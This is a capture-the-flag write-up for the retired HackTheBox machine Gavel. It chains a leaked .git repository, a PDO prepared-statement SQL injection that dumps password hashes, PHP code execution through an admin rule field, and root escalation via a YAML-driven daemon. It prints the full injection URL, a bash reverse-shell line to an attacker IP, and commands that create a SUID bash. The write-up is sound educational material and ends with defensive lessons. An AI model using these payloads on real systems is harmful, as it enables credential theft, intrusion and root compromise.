---
title: "Gavel"
date: 2026-03-07
tags: [linux, web, sqli, git-dumper, php, rce, yaml, suid, privesc]
difficulty: medium
platform: HTB
description: "Linux web box: exposed .git repo leaks PHP source revealing a SQLi, admin panel RCE via PHP rule engine, then privesc by abusing a root-run auction daemon that executes YAML-defined PHP rules."
summary: "An exposed .git repo reveals a SQL injection, and root’s auction daemon runs my PHP"
featured: false
scene: gavel
chain: [".git leak", "SQLi", "Rule engine RCE", "Auction daemon", "root"]
---

## Overview

| Field | Details |
|---|---|
| **Machine** | Gavel |
| **OS** | Linux |
| **Difficulty** | Medium |
| **Status** | Retired |

## TL;DR

- ffuf finds `/.git/` exposed on the web server
- git-dumper reconstructs source → SQL injection in `inventory.php`: `sort` lands in the query as a column name, `user_id` carries the payload
- SQLi dumps `auctioneer` bcrypt hash → john cracks it → admin panel access
- PHP reverse shell injected into "edit rule" field → shell as `www-data` → su to `auctioneer`
- Root daemon reads YAML files and executes PHP `rule` field → overwrite `php.ini` to unlock `system()` → SUID bash → root

## Tools Used

- nmap, ffuf, git-dumper, burpsuite, john, netcat, gavel-util

## Setup / Notes

```bash
echo "<ip> gavel.htb" | sudo tee -a /etc/hosts
```

---

## Recon

```bash
nmap -p- -sC -sV gavel.htb
```

![nmap: ports 22 and 80 open](/images/writeups/gavel/nmap.png)

Two ports: 22 (SSH) and 80 (HTTP). All attack surface is on the web app.

---

## Enumeration

Visiting `http://gavel.htb` shows a functional auction platform:

![Gavel auction web app](/images/writeups/gavel/gavelwb1.png)

### Discovering Hidden Endpoints

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -u http://gavel.htb/FUZZ -e .php
```

Key finds:
- `/admin.php`: admin dashboard (requires auth)
- `/inventory.php`: user inventory
- `/.git/`: exposed Git repository

### Dumping the Git Repository

```bash
git-dumper http://gavel.htb/.git/ ./gavel-source
```

![git-dumper extracting source](/images/writeups/gavel/git-dumper.png)

We now have the full PHP source. Never deploy `.git/` to production.

### Understanding the SQL Injection Through Source Code

The vulnerability is in `inventory.php`:

```php
$sortItem = $_POST['sort'] ?? $_GET['sort'] ?? 'item_name';
$userId = $_POST['user_id'] ?? $_GET['user_id'] ?? $_SESSION['user']['id'];
$col = "`" . str_replace("`", "", $sortItem) . "`";
$itemMap = [];
$itemMeta = $pdo->prepare("SELECT name, description, image FROM items WHERE name = ?");
try {
    if ($sortItem === 'quantity') {
        $stmt = $pdo->prepare("SELECT item_name, item_image, item_description, quantity FROM inventory WHERE user_id = ? ORDER BY quantity DESC");
        $stmt->execute([$userId]);
    } else {
        $stmt = $pdo->prepare("SELECT $col FROM inventory WHERE user_id = ? ORDER BY item_name ASC");
        $stmt->execute([$userId]);
    }
    $results = $stmt->fetchAll(PDO::FETCH_ASSOC);
} catch (Exception $e) {
    $results = [];
}
```

By studying the code directly, you understand:

- **Where the hole is**: `$userId` is bound with a `?`, so on its own it's safe. `$sortItem` isn't. It gets wrapped in backticks and pasted straight into the query as a column name, before `prepare()` ever sees it. Placeholders can only protect values, not column names.

- **The backtick handling**: The code strips backticks from `$sortItem`, so we can't simply break out of the column name. But it doesn't strip a `?`, and that turns out to be enough.

- **Why `?` matters**: By default PDO doesn't send real prepared statements to MySQL. It emulates them: PDO scans the query for `?` itself and pastes in the quoted value. If we get a `?` into the column name and PDO mistakes it for a placeholder, our `user_id` lands in the middle of the column name instead of in the `WHERE`.

- **The logic flow**: `sort=quantity` takes the first branch, where nothing is pasted into the query. Any other value reaches the second branch with `$col`, and that's the vulnerable one.

Back on `gavel.htb`, I made an account to test `/inventory.php`:

![Register page](/images/writeups/gavel/register-page.png)

---

## Exploit

![inventory.php](/images/writeups/gavel/inventory.png)

### Crafting the SQL Injection Payload

Now that you understand the vulnerability from reading the source code, it's time to exploit it. The goal is to dump the user credentials from the database, specifically targeting the `users` table where usernames and password hashes are stored.

The payload you'll craft looks like this:

```
http://gavel.htb/inventory.php?user_id=x`+FROM+(SELECT+CONCAT(username,0x3a,password)+AS+`%27x`+from+users)y;--+-&sort=\?;--+-%00
```

The two parameters work together: `sort` plants the fake placeholder, `user_id` is what gets pasted into it. Let's break down what's happening here, piece by piece:

**The Payload Anatomy:**

```
&sort=\?;--+-%00
```
This becomes the column name, so the query PDO receives starts with ``SELECT `\?;-- -<NUL>` FROM inventory``. Normally PDO recognises everything between backticks as an identifier and ignores a `?` inside it. The null byte (`%00`) breaks that rule: PDO's scanner doesn't accept it inside an identifier, gives up on the backticks and reads the `?` as a placeholder. The `-- -` then makes PDO treat the rest of the line as a comment, including the real `?` in the `WHERE`. That leaves exactly one placeholder for exactly one value.

```
user_id=x`
```
PDO pastes this value where our `?` was, wrapped in single quotes. Backticks mean nothing inside a string, so PDO doesn't escape them. MySQL, however, is still reading a column name at that point, and our backtick closes it. The column is now called `\'x`: the backslash from `sort`, the quote PDO added, and our `x`.

```
+FROM+(SELECT+CONCAT(username,0x3a,password)+AS+`%27x`+from+users)y;
```
This is the part that does the work. We bring our own `FROM` with a subquery that pulls `username` and `password` from the `users` table, joined with a colon (`0x3a` is the hex code for `:`). The outer query asks for a column called `\'x`, so the subquery has to return one with that exact name. That's what the `%27` (`'`) is for: PDO escapes it to `\'`, and the alias becomes `\'x` too.

```
--+-
```
This is an SQL comment. It hides the closing quote PDO adds and everything left of the original query.

### Why This Works

The original query was supposed to be:

```sql
SELECT `item_name` FROM inventory WHERE user_id = ? ORDER BY item_name ASC
```

But after PDO has filled in our value, MySQL receives this:

```sql
SELECT `\'x` FROM (SELECT CONCAT(username,0x3a,password) AS `\'x` from users)y;-- -';-- -<NUL>` FROM inventory WHERE user_id = ? ORDER BY item_name ASC
```

Everything after the first `-- -` is a comment. MySQL runs our subquery and the page shows the credentials as if they were inventory items.

### Executing the Attack

Go to your browser and put the URL with the SQLi in. The database executes the subquery and returns credentials in the page:

![SQLi successful: auctioneer hash dumped](/images/writeups/gavel/sqli-succ.png)

The hash is bcrypt (`$2y$` prefix).

### Crack the Hash

```bash
john --format=bcrypt --wordlist=/usr/share/wordlists/rockyou.txt auctioneer.hash
```

Password cracked. Log in at `http://gavel.htb/admin.php`.

### PHP RCE via Edit Rule

The admin panel has an "edit rule" field that's executed server-side as PHP:

![Admin panel](/images/writeups/gavel/webadmin.png)

![Edit rule field](/images/writeups/gavel/setting.png)

In the edit rule field, paste a reverse shell:

```php
system('bash -c "bash -i >& /dev/tcp/YOUR_IP/4444 0>&1"'); return true;
```

The page refreshes every second. Paste quickly and click Edit. Set up your listener:

```bash
nc -lvnp 4444
```

Place a bid on the auction where you set the rule. The PHP executes when the bid is processed:

![shell as www-data](/images/writeups/gavel/www%20data.png)

Switch to `auctioneer`:

```bash
su auctioneer  # use the cracked password
```

![user.txt as auctioneer](/images/writeups/gavel/user.png)

---

## Privilege Escalation: YAML Rule Engine

In `/opt/gavel/` there's a `sample.yaml` showing how the auction daemon works:

![sample.yaml](/images/writeups/gavel/sample-yaml.png)

The daemon runs as root and evaluates the `rule` field as PHP. The config at `/opt/gavel/.config/php/php.ini` restricts `system()` via `disable_functions`, but we can overwrite it using the same rule engine.

### Step 1: Remove PHP Restrictions

Create a YAML that overwrites `php.ini`:

```bash
cat << 'EOF' > fix_ini.yaml
name: fixini
description: fix php ini
image: "x.png"
price: 1
rule_msg: "fixini"
rule: file_put_contents('/opt/gavel/.config/php/php.ini', "engine=On\ndisable_functions=\nopen_basedir=\n"); return false;
EOF

/usr/local/bin/gavel-util submit /home/auctioneer/fix_ini.yaml
```

Bid on the "fixini" auction in the web UI to trigger the rule. Verify:

```bash
cat /opt/gavel/.config/php/php.ini
# disable_functions= and open_basedir= should now be empty
```

### Step 2: Create SUID bash

```bash
cat << 'EOF' > rootshell.yaml
name: rootshell
description: make suid bash
image: "x.png"
price: 1
rule_msg: "rootshell"
rule: system('cp /bin/bash /opt/gavel/rootbash; chmod u+s /opt/gavel/rootbash'); return false;
EOF

/usr/local/bin/gavel-util submit /home/auctioneer/rootshell.yaml
```

Bid on the "rootshell" auction. The daemon (running as root) executes `system()` and creates a SUID bash:

```bash
ls -l /opt/gavel/rootbash
# -rwsr-xr-x 1 root root ...
```

```bash
/opt/gavel/rootbash -p
id
# uid=1001(auctioneer) gid=1001(auctioneer) euid=0(root)
```

![root shell via SUID bash](/images/writeups/gavel/root.png)

![root.txt](/images/writeups/gavel/pwned.png)

---

## Lessons Learned

- Never expose `.git/` in production, the entire source history is recoverable with git-dumper
- Prepared statements only protect values, not identifiers. Check column names against an allowlist, and turn off PDO's emulated prepares (`PDO::ATTR_EMULATE_PREPARES`)
- "Rule engines" that execute user-controlled strings are RCE primitives; treat them accordingly
- php.ini sandboxing is only effective if the config file itself is unwritable
- SUID copies of `/bin/bash` are a one-step persistent root escalation, audit for them regularly

## References

- [git-dumper](https://github.com/arthaud/git-dumper)
- [SQLi in PDO](https://slcyber.io/research-center/a-novel-technique-for-sql-injection-in-pdos-prepared-statements/)
- [Linux privilege escalation basics](https://delinea.com/blog/linux-privilege-escalation)
